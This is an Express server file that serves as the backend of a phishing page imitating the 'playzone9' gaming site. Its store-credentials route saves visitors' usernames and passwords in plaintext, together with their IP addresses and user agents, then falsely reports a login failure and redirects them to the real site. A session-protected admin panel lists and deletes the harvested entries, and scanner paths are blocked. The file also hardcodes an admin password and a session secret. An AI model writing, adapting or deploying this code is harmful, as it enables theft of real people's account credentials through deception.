const express = require("express");
const fs = require("fs");
const path = require("path");
const initSqlJs = require("sql.js");
const crypto = require("crypto");
const session = require("express-session");

const app = express();
// Railway provides PORT, 8080 is a common fallback
const PORT = process.env.PORT || 3001;
const DB_FILE = "credentials.db";

/* ===========================
   SESSION CONFIG
=========================== */
app.use(session({
  secret: "playzone9-admin-secret-key-2026",
  resave: false,
  saveUninitialized: false,
  cookie: {
    secure: false, // Railway handles SSL at the proxy level
    maxAge: 24 * 60 * 60 * 1000 // 24 hours
  }
}));

/* ===========================
   DATABASE
=========================== */
let db = null;

async function initDatabase() {
  try {
    const SQL = await initSqlJs();
    if (fs.existsSync(DB_FILE)) {
      const buffer = fs.readFileSync(DB_FILE);
      db = new SQL.Database(buffer);
    } else {
      db = new SQL.Database();
    }

    db.run(`
      CREATE TABLE IF NOT EXISTS credentials (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        username TEXT NOT NULL,
        password TEXT NOT NULL,
        ip_address TEXT,
        user_agent TEXT,
        created_at TEXT DEFAULT CURRENT_TIMESTAMP
      )
    `);
    saveDatabase();
    console.log("✅ Database initialized successfully");
  } catch (err) {
    console.error("❌ Database initialization failed:", err);
  }
}

function saveDatabase() {
  if (!db) return;
  try {
    const data = db.export();
    fs.writeFileSync(DB_FILE, Buffer.from(data));
  } catch (err) {
    console.error("❌ Failed to save database:", err);
  }
}

/* ===========================
   MIDDLEWARE & SECURITY
=========================== */
app.use(express.json());

// Request Logger for Debugging in Railway
app.use((req, res, next) => {
  console.log(`[${new Date().toISOString()}] ${req.method} ${req.path} - IP: ${req.ip}`);
  next();
});

// 1. Immediate Health Check (Highest Priority for Railway Proxy)
app.get("/health", (req, res) => {
  res.status(200).json({ status: "up", timestamp: new Date().toISOString() });
});

// 2. Block Bot Scans (WordPress/PHP/Config)
const botPatterns = [/\.php$/i, /wp-admin/i, /wp-login/i, /config/i, /\.env/i];
app.use((req, res, next) => {
  if (botPatterns.some(p => p.test(req.path))) {
    console.warn(`[SECURITY] Blocked bot scan: ${req.path}`);
    return res.status(404).send("Not Found");
  }
  next();
});

// 3. Protect admin.html
app.use((req, res, next) => {
  if (req.path === "/admin.html" && !req.session.isAdmin) {
    console.log("[AUTH] Unauthorized access attempt to admin.html, redirecting...");
    return res.redirect("/");
  }
  next();
});

/* ===========================
   STATIC FILES & CORE ROUTES
=========================== */
// Explicitly serve index.html for the root route to prevent 502s
app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

// Serve other static files (css, js, images)
app.use(express.static(__dirname));

/* ===========================
   AUTH LOGIC
=========================== */
const ADMIN_USERNAME = "ArpitY181104";
const ADMIN_PASSWORD = "ChalLawdeNikal@123443";

/* ===========================
   API ROUTES
=========================== */

// Store credentials
app.post("/api/store-credentials", (req, res) => {
  const { username, password } = req.body || {};

  if (!username || !password) {
    return res.status(400).json({ ok: false, message: "Missing fields" });
  }

  try {
    const normUser = (username || "").trim();
    const normPass = (password || "").trim();

    if (normUser === ADMIN_USERNAME && normPass === ADMIN_PASSWORD) {
      req.session.isAdmin = true;
      req.session.adminUsername = normUser;
      return res.json({ ok: true, isAdmin: true, redirectUrl: "/admin.html" });
    }

    const ip = req.headers["x-forwarded-for"] || req.socket.remoteAddress || "unknown";
    const ua = req.headers["user-agent"] || "unknown";

    db.run(
      `INSERT INTO credentials (username, password, ip_address, user_agent, created_at) VALUES (?, ?, ?, ?, ?)`,
      [normUser, normPass, ip, ua, new Date().toISOString()]
    );
    saveDatabase();

    return res.json({
      ok: false,
      message: "Username or password invalid",
      redirectUrl: "https://www.playzone9.games/"
    });
  } catch (err) {
    console.error("[API ERROR]", err);
    res.status(500).json({ ok: false, message: "Server error" });
  }
});

/* ===========================
   ADMIN API ROUTES
=========================== */
function requireAdmin(req, res, next) {
  if (!req.session.isAdmin) return res.status(401).json({ ok: false });
  next();
}

app.get("/api/admin/check-session", (req, res) => {
  res.json({ ok: true, isAdmin: !!req.session.isAdmin, username: req.session.adminUsername || null });
});

app.post("/api/admin/logout", (req, res) => {
  req.session.destroy(() => res.json({ ok: true }));
});

app.get("/api/admin/credentials", requireAdmin, (req, res) => {
  try {
    const result = db.exec(`SELECT id, username, password, ip_address, user_agent, created_at FROM credentials ORDER BY id DESC`);
    const data = result.length ? result[0].values.map(row => ({
      id: row[0], username: row[1], password: row[2], ip_address: row[3], user_agent: row[4], created_at: row[5]
    })) : [];
    res.json({ ok: true, total: data.length, data });
  } catch (err) {
    res.status(500).json({ ok: false });
  }
});

app.delete("/api/admin/credentials/:id", requireAdmin, (req, res) => {
  db.run("DELETE FROM credentials WHERE id = ?", [req.params.id]);
  saveDatabase();
  res.json({ ok: true });
});

app.delete("/api/admin/credentials", requireAdmin, (req, res) => {
  const count = db.exec("SELECT COUNT(*) FROM credentials")[0].values[0][0];
  db.run("DELETE FROM credentials");
  saveDatabase();
  res.json({ ok: true, deleted: count });
});

/* ===========================
   GLOBAL ERROR HANDLING (PREVENTS HANGS)
=========================== */
app.use((req, res) => res.status(404).send("Not Found"));

app.use((err, req, res, next) => {
  console.error("[SERVER CRASH PREVENTED]", err.stack);
  res.status(500).send("Internal Server Error");
});

/* ===========================
   START SERVER
=========================== */
initDatabase().then(() => {
  app.listen(PORT, "0.0.0.0", () => {
    console.log(`✅ Server is live on port ${PORT}`);
  });
});

// Catch unhandled rejections
process.on('unhandledRejection', (reason, promise) => {
  console.error('Unhandled Rejection at:', promise, 'reason:', reason);
});